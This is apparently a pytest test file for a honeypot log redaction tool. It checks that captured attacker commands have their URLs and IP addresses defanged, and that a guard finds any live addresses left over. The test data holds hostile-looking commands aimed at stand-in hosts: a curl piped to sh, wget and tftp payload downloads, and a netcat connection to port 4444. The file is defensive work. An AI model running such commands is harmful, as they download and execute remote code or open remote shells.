import pytest

from honeylab.redact import defang


@pytest.mark.parametrize(
    ("text", "shown"),
    [
        ("wget http://198.51.100.20/x86", "wget hxxp://198.51.100[.]20/x86"),
        ("curl -s https://evil.example/a.sh|sh", "curl -s hxxps://evil[.]example/a.sh|sh"),
        ("wget HTTP://203.0.113.9:8080/b", "wget hxxp://203.0.113[.]9:8080/b"),
        ("tftp -g -r x 203.0.113.9", "tftp -g -r x 203.0.113[.]9"),
        ("nc 203.0.113.9:4444", "nc 203.0.113[.]9:4444"),
        ("ping 2001:db8::42", "ping 2001[:]db8[:][:]42"),
        ("wget http://[2001:db8::1]/x", "wget hxxp://[2001[:]db8[:][:]1]/x"),
        ("ftp://198.51.100.1/a", "fxp://198.51.100[.]1/a"),
        ("uname -a; echo 10:30:15", "uname -a; echo 10:30:15"),
        ("cat /etc/os-release", "cat /etc/os-release"),
    ],
)
def test_defang(text, shown):
    assert defang(text) == shown


def test_nothing_live_is_left():
    from honeylab.patterns import IPV4, URL

    text = "cd /tmp; wget http://198.51.100.20/x; tftp 203.0.113.9; curl https://a.example/b"
    out = defang(text)
    assert not URL.search(out) and not IPV4.search(out)


def test_ipv6_at_the_end_of_a_sentence_is_defanged():
    assert defang("seen from 2001:db8::42.") == "seen from 2001[:]db8[:][:]42."


# --- the guard ---------------------------------------------------------------------------


@pytest.mark.parametrize(
    ("text", "found"),
    [
        ("from 203.0.113.7 at 10:30:15", ["203.0.113.7"]),
        ("nc 203.0.113.9:4444", ["203.0.113.9"]),
        ("src 2001:db8::42.", ["2001:db8::42"]),
        ("a ::ffff:198.51.100.1 b", ["198.51.100.1"]),
        ("hxxp://198.51.100[.]20/x86 and 2001[:]db8[:][:]42", []),
        ("version 999.1.1.1 and 1.2.3", []),
        ("time 10:30:15, hash 5e884898da28", []),
    ],
)
def test_find_addresses(text, found):
    from honeylab.redact import find_addresses

    assert find_addresses(text) == found


def test_defanged_text_passes_the_guard():
    from honeylab.redact import find_addresses

    text = "wget http://198.51.100.20/x; tftp 203.0.113.9; ping 2001:db8::42"
    assert find_addresses(text) and not find_addresses(defang(text))


@pytest.mark.parametrize(
    ("host", "shown"),
    [
        ("198.51.100.20", "198.51.100[.]20"),
        ("evil.example", "evil[.]example"),
        ("cdn.evil.example", "cdn.evil[.]example"),
        ("2001:db8::1", "2001[:]db8[:][:]1"),
        ("localhost", "localhost"),
    ],
)
def test_defang_host(host, shown):
    from honeylab.redact import defang_host, find_addresses

    assert defang_host(host) == shown
    assert find_addresses(defang_host(host)) == []
